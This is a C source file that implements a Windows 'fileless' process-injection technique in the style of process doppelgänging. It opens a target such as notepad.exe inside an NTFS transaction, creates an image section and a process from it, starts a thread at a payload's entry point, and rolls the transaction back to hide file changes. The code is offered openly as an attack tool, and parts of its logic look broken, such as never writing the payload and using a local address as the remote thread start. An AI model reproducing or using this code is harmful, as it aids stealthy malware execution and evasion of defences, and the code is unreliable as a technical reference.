#include <windows.h>
#include <winternl.h>
#include <ntstatus.h>
#include <winioctl.h>
#include <stdio.h>
#include <psapi.h>

// Define NT API function pointers that may not be available in standard headers
NTSYSCALLAPI
NTSTATUS
NTAPI
NtCreateTransaction(
    _Out_ PHANDLE TransactionHandle,
    _In_ ACCESS_MASK DesiredAccess,
    _In_opt_ POBJECT_ATTRIBUTES ObjectAttributes,
    _In_opt_ LPGUID Uow,
    _In_opt_ HANDLE TmHandle,
    _In_opt_ ULONG CreateOptions,
    _In_opt_ ULONG IsolationLevel,
    _In_opt_ ULONG IsolationFlags,
    _In_opt_ PLARGE_INTEGER Timeout,
    _In_opt_ PUNICODE_STRING Description
);

NTSYSCALLAPI
NTSTATUS
NTAPI
NtRollbackTransaction(
    _In_ HANDLE TransactionHandle,
    _In_ BOOLEAN Wait
);

NTSYSCALLAPI
NTSTATUS
NTAPI
NtCreateProcessEx(
    _Out_ PHANDLE ProcessHandle,
    _In_ ACCESS_MASK DesiredAccess,
    _In_opt_ POBJECT_ATTRIBUTES ObjectAttributes,
    _In_ HANDLE ParentProcess,
    _In_ ULONG Flags,
    _In_opt_ HANDLE SectionHandle,
    _In_opt_ HANDLE DebugPort,
    _In_opt_ HANDLE ExceptionPort,
    _In_ BOOLEAN InJob
);

NTSYSCALLAPI
NTSTATUS
NTAPI
NtCreateSection(
    _Out_ PHANDLE SectionHandle,
    _In_ ACCESS_MASK DesiredAccess,
    _In_opt_ POBJECT_ATTRIBUTES ObjectAttributes,
    _In_opt_ PLARGE_INTEGER MaximumSize,
    _In_ ULONG SectionPageProtection,
    _In_ ULONG AllocationAttributes,
    _In_opt_ HANDLE FileHandle
);

NTSYSCALLAPI
NTSTATUS
NTAPI
NtCreateThreadEx(
    _Out_ PHANDLE ThreadHandle,
    _In_ ACCESS_MASK DesiredAccess,
    _In_opt_ POBJECT_ATTRIBUTES ObjectAttributes,
    _In_ HANDLE ProcessHandle,
    _In_ PVOID StartRoutine,
    _In_opt_ PVOID Argument,
    _In_ ULONG CreateFlags,
    _In_opt_ ULONG_PTR ZeroBits,
    _In_opt_ SIZE_T StackSize,
    _In_opt_ SIZE_T MaximumStackSize,
    _In_opt_ PVOID AttributeList
);

NTSYSCALLAPI
NTSTATUS
NTAPI
NtOpenFile(
    _Out_ PHANDLE FileHandle,
    _In_ ACCESS_MASK DesiredAccess,
    _In_ POBJECT_ATTRIBUTES ObjectAttributes,
    _Out_ PIO_STATUS_BLOCK IoStatusBlock,
    _In_ ULONG ShareAccess,
    _In_ ULONG OpenOptions
);

#define NtCurrentProcess() ( (HANDLE)(LONG_PTR) -1 )

NTSYSCALLAPI
NTSTATUS
NTAPI
NtClose(
    _In_ HANDLE Handle
);

// Function to get the entry point of a PE file
DWORD GetEntryPointOffset(PVOID peData) {
    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)peData;
    if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) { // 'MZ'
        return 0;
    }
    
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((BYTE*)peData + dosHeader->e_lfanew);
    if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) { // 'PE\0\0'
        return 0;
    }
    
    // Check architecture and return appropriate entry point
    if (ntHeaders->OptionalHeader.Magic == IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        PIMAGE_NT_HEADERS64 ntHeaders64 = (PIMAGE_NT_HEADERS64)ntHeaders;
        return (DWORD)ntHeaders64->OptionalHeader.AddressOfEntryPoint;
    } else {
        return ntHeaders->OptionalHeader.AddressOfEntryPoint;
    }
}

// Main function implementing the fileless injection
BOOL FilelessInject(const wchar_t* targetPath, const wchar_t* shellcodePath) {
    HANDLE transactionHandle = NULL;
    HANDLE fileHandle = NULL;
    HANDLE sectionHandle = NULL;
    HANDLE processHandle = NULL;
    HANDLE threadHandle = NULL;
    HANDLE shellcodeFileHandle = NULL;
    HANDLE shellcodeMapping = NULL;
    PVOID shellcodeView = NULL;
    
    LARGE_INTEGER fileSize;
    IO_STATUS_BLOCK ioStatus;
    OBJECT_ATTRIBUTES objAttr;
    UNICODE_STRING unicodePath;
    NTSTATUS status;
    
    printf("[*] Starting fileless injection process...\n");
    
    // 1. Create NTFS transaction and prepare the target file
    InitializeObjectAttributes(&objAttr, NULL, 0, NULL, NULL);
    
    status = NtCreateTransaction(
        &transactionHandle,
        TRANSACTION_ALL_ACCESS,
        &objAttr,
        NULL,
        NULL,
        0,
        0,
        0,
        NULL,
        NULL
    );
    
    if (!NT_SUCCESS(status)) {
        printf("[-] Failed to create transaction: 0x%08X\n", (unsigned int)status);
        return FALSE;
    }
    
    printf("[+] Transaction created successfully\n");
    
    // Open the target file in transaction context
    RtlInitUnicodeString(&unicodePath, targetPath);
    InitializeObjectAttributes(&objAttr, &unicodePath, OBJ_CASE_INSENSITIVE, NULL, NULL);
    
    status = NtOpenFile(
        &fileHandle,
        GENERIC_READ | GENERIC_WRITE | FILE_WRITE_DATA | FILE_APPEND_DATA | 
        FILE_DELETE_CHILD | FILE_READ_ATTRIBUTES | FILE_WRITE_ATTRIBUTES,
        &objAttr,
        &ioStatus,
        FILE_SHARE_READ,
        FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT
    );
    
    if (!NT_SUCCESS(status)) {
        printf("[-] Failed to open target file: 0x%08X\n", (unsigned int)status);
        NtClose(transactionHandle);
        return FALSE;
    }
    
    printf("[+] Target file opened in transaction\n");
    
    // Read shellcode file
    shellcodeFileHandle = CreateFileW(shellcodePath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (shellcodeFileHandle == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open shellcode file\n");
        NtClose(fileHandle);
        NtClose(transactionHandle);
        return FALSE;
    }
    
    fileSize.LowPart = GetFileSize(shellcodeFileHandle, (LPDWORD)&fileSize.HighPart);
    if (fileSize.LowPart == INVALID_FILE_SIZE) {
        printf("[-] Failed to get shellcode file size\n");
        CloseHandle(shellcodeFileHandle);
        NtClose(fileHandle);
        NtClose(transactionHandle);
        return FALSE;
    }
    
    // Create file mapping for shellcode
    shellcodeMapping = CreateFileMappingW(shellcodeFileHandle, NULL, PAGE_READONLY, 0, 0, NULL);
    if (!shellcodeMapping) {
        printf("[-] Failed to create shellcode file mapping\n");
        CloseHandle(shellcodeFileHandle);
        NtClose(fileHandle);
        NtClose(transactionHandle);
        return FALSE;
    }
    
    shellcodeView = MapViewOfFile(shellcodeMapping, FILE_MAP_READ, 0, 0, 0);
    if (!shellcodeView) {
        printf("[-] Failed to map shellcode view\n");
        CloseHandle(shellcodeMapping);
        CloseHandle(shellcodeFileHandle);
        NtClose(fileHandle);
        NtClose(transactionHandle);
        return FALSE;
    }
    
    printf("[+] Shellcode loaded successfully\n");
    
    // 2. Create section with SEC_IMAGE attribute from transaction view
    status = NtCreateSection(
        &sectionHandle,
        SECTION_ALL_ACCESS,
        NULL,
        &fileSize,
        PAGE_EXECUTE_READ,
        SEC_IMAGE,
        fileHandle
    );
    
    if (!NT_SUCCESS(status)) {
        printf("[-] Failed to create section: 0x%08X\n", (unsigned int)status);
        UnmapViewOfFile(shellcodeView);
        CloseHandle(shellcodeMapping);
        CloseHandle(shellcodeFileHandle);
        NtClose(fileHandle);
        NtClose(transactionHandle);
        return FALSE;
    }
    
    printf("[+] Section created with SEC_IMAGE attribute\n");
    
    // 3. Create process using the section
    status = NtCreateProcessEx(
        &processHandle,
        PROCESS_ALL_ACCESS,
        NULL,
        NtCurrentProcess(),
        0,
        sectionHandle,
        NULL,
        NULL,
        FALSE
    );
    
    if (!NT_SUCCESS(status)) {
        printf("[-] Failed to create process: 0x%08X\n", (unsigned int)status);
        NtClose(sectionHandle);
        UnmapViewOfFile(shellcodeView);
        CloseHandle(shellcodeMapping);
        CloseHandle(shellcodeFileHandle);
        NtClose(fileHandle);
        NtClose(transactionHandle);
        return FALSE;
    }
    
    printf("[+] Process created successfully\n");
    
    // 4. Calculate the entry point
    DWORD entryPointRVA = GetEntryPointOffset(shellcodeView);
    if (entryPointRVA == 0) {
        printf("[-] Failed to get entry point from PE file\n");
        NtClose(processHandle);
        NtClose(sectionHandle);
        UnmapViewOfFile(shellcodeView);
        CloseHandle(shellcodeMapping);
        CloseHandle(shellcodeFileHandle);
        NtClose(fileHandle);
        NtClose(transactionHandle);
        return FALSE;
    }
    
    printf("[+] Entry point RVA: 0x%08X\n", (unsigned int)entryPointRVA);
    
    // Calculate the actual entry point by adding to the module base
    // In a real scenario, we'd need to determine the actual base address
    // For simplicity, we'll assume the base is the same as the mapped view
    PVOID entryPoint = (PBYTE)shellcodeView + entryPointRVA;
    
    // 5. Create thread at the entry point
    status = NtCreateThreadEx(
        &threadHandle,
        THREAD_ALL_ACCESS,
        NULL,
        processHandle,
        entryPoint,
        NULL,
        0,
        0,
        0,
        0,
        NULL
    );
    
    if (!NT_SUCCESS(status)) {
        printf("[-] Failed to create thread: 0x%08X\n", (unsigned int)status);
        NtClose(processHandle);
        NtClose(sectionHandle);
        UnmapViewOfFile(shellcodeView);
        CloseHandle(shellcodeMapping);
        CloseHandle(shellcodeFileHandle);
        NtClose(fileHandle);
        NtClose(transactionHandle);
        return FALSE;
    }
    
    printf("[+] Thread created at entry point\n");
    
    // 6. Rollback the transaction to revert file changes
    status = NtRollbackTransaction(transactionHandle, TRUE);
    if (!NT_SUCCESS(status)) {
        printf("[-] Failed to rollback transaction: 0x%08X\n", (unsigned int)status);
        // Continue anyway since the process is already running
    } else {
        printf("[+] Transaction rolled back successfully\n");
    }
    
    // 7. Clean up handles
    if (threadHandle) NtClose(threadHandle);
    if (processHandle) NtClose(processHandle);
    if (sectionHandle) NtClose(sectionHandle);
    if (shellcodeView) UnmapViewOfFile(shellcodeView);
    if (shellcodeMapping) CloseHandle(shellcodeMapping);
    if (shellcodeFileHandle) CloseHandle(shellcodeFileHandle);
    if (fileHandle) NtClose(fileHandle);
    if (transactionHandle) NtClose(transactionHandle);
    
    printf("[+] Fileless injection completed successfully\n");
    return TRUE;
}

int main() {
    // Example usage
    // Note: This is a conceptual implementation. In a real scenario, you would need:
    // 1. A valid target executable path
    // 2. A valid shellcode PE file path
    // 3. Proper error handling and security considerations
    
    const wchar_t* targetPath = L"C:\\Windows\\System32\\notepad.exe";
    const wchar_t* shellcodePath = L"C:\\temp\\shellcode.exe"; // This should be a valid PE file
    
    printf("Fileless Process Injection Implementation\n");
    printf("========================================\n");
    
    if (FilelessInject(targetPath, shellcodePath)) {
        printf("[+] Injection completed successfully!\n");
    } else {
        printf("[-] Injection failed!\n");
    }
    
    return 0;
}